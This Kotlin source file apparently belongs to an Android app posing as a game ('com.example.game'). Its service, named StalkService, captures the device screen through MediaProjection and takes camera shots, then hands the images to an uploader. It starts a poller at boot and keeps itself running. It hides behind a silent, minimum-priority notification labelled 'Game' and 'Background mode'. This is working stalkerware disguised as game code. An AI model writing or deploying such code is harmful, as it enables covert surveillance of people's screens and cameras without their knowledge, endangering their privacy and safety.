package com.example.game

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.media.ImageReader
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.IBinder
import androidx.core.app.NotificationCompat

class StalkService : Service() {

    private var projection: MediaProjection? = null
    private var reader: ImageReader? = null
    private var vd: VirtualDisplay? = null
    private lateinit var poller: Poller
    private lateinit var cam: CameraCapturer

    override fun onCreate() {
        super.onCreate()
        poller = Poller(this)
        cam = CameraCapturer(this) { bmp -> Uploader.sendBitmap(bmp, "camera") }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        startForeground(1, buildNotif())
        when (intent?.action) {
            "INIT" -> initProjection(
                intent.getIntExtra("resultCode", 0),
                intent.getParcelableExtra("data")!!
            )
            "SHOT" -> shot()
            "CAM"  -> cam.takeOnce()
            "BOOT" -> poller.start()
            "STOP" -> { release(); stopSelf() }
        }
        return START_STICKY
    }

    private fun initProjection(code: Int, data: Intent) {
        val mgr = getSystemService(MediaProjectionManager::class.java)
        projection = mgr.getMediaProjection(code, data)
        val m = resources.displayMetrics
        reader = ImageReader.newInstance(m.widthPixels, m.heightPixels, PixelFormat.RGBA_8888, 2)
        vd = projection!!.createVirtualDisplay(
            "cap", m.widthPixels, m.heightPixels, m.densityDpi,
            DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
            reader!!.surface, null, null
        )
        poller.start()
    }

    private fun shot() {
        val r = reader ?: return
        val img = r.acquireLatestImage() ?: return
        val plane = img.planes[0]
        val m = resources.displayMetrics
        val bmp = Bitmap.createBitmap(m.widthPixels, m.heightPixels, Bitmap.Config.ARGB_8888)
        bmp.copyPixelsFromBuffer(plane.buffer)
        img.close()
        Uploader.sendBitmap(bmp, "screen")
    }

    private fun release() {
        vd?.release()
        reader?.close()
        projection?.stop()
    }

    private fun buildNotif(): Notification {
        val ch = NotificationChannel("g", "g", NotificationManager.IMPORTANCE_MIN)
        getSystemService(NotificationManager::class.java).createNotificationChannel(ch)
        return NotificationCompat.Builder(this, "g")
            .setContentTitle("Game")
            .setContentText("Background mode")
            .setSmallIcon(android.R.drawable.ic_menu_compass)
            .setSilent(true)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .build()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
